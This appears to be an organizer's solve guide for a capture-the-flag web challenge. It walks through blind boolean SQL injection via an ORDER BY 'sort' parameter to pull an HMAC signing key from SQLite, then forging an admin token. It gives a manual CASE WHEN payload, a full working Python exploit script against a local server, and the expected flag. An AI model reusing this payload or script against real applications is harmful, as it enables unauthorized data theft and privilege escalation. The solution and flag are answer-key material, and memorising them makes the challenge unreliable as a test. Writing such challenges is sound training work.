# Organizer Solve Guide - Intern Notes Hard

## Intended vulnerability chain

1. Login as `guest:guest`.
2. Notice the dashboard gives a signed intern token.
3. Notice the promotion page rejects intern-role tokens but accepts valid signatures.
4. Notice `/search` has a `sort` parameter.
5. `q` is safe, but `sort` is placed directly into `ORDER BY`.
6. Use blind boolean `ORDER BY CASE WHEN (...) THEN title ELSE id END` to extract the HMAC key from the SQLite `settings` table.
7. Forge a token with `role=admin`.
8. Submit the forged token to `/promote`.

## Why it requires logic

The challenge does not print SQL errors and does not directly leak arbitrary query rows. Solvers must compare result ordering. If the condition is true, the first title is `Alpha Welcome`; if false, the first title is `Zebra Rollout`.

## Manual payload example

URL-encode this as the `sort` parameter:

```sql
CASE WHEN (SELECT substr(value,1,1) FROM settings WHERE name='invite_key')='v' THEN title ELSE id END
```

The first result becomes `Alpha Welcome` when the guessed character is correct.

## Full solve script

```python
import base64
import hashlib
import hmac
import json
import string
import requests

BASE = "http://127.0.0.1:5001"
s = requests.Session()
s.post(BASE + "/login", data={"username": "guest", "password": "guest"})

alphabet = string.ascii_letters + string.digits + "-_{}.:/!@#$%^&*()+='[] ";
key = ""

for pos in range(1, 80):
    found = False
    for ch in alphabet:
        payload = "CASE WHEN (SELECT substr(value,%d,1) FROM settings WHERE name='invite_key')=%r THEN title ELSE id END" % (pos, ch)
        r = s.get(BASE + "/search", params={"q": "", "sort": payload})
        if "Alpha Welcome" in r.text.split("<tbody>", 1)[1].split("</tbody>", 1)[0].split("<tr>", 2)[1]:
            key += ch
            print("key =", key)
            found = True
            break
    if not found:
        break

print("final key:", key)

def b64u(data):
    return base64.urlsafe_b64encode(data).decode().rstrip("=")

payload = {"iat": 1, "role": "admin", "user": "guest"}
body = b64u(json.dumps(payload, separators=(",", ":"), sort_keys=True).encode())
sig = hmac.new(key.encode(), body.encode(), hashlib.sha256).hexdigest()
token = body + "." + sig
print("token:", token)

r = s.post(BASE + "/promote", data={"token": token})
print(r.text)
```

## Expected flag

`CRCTF{order_by_blind_sqli_to_forge_the_promotion_token}`
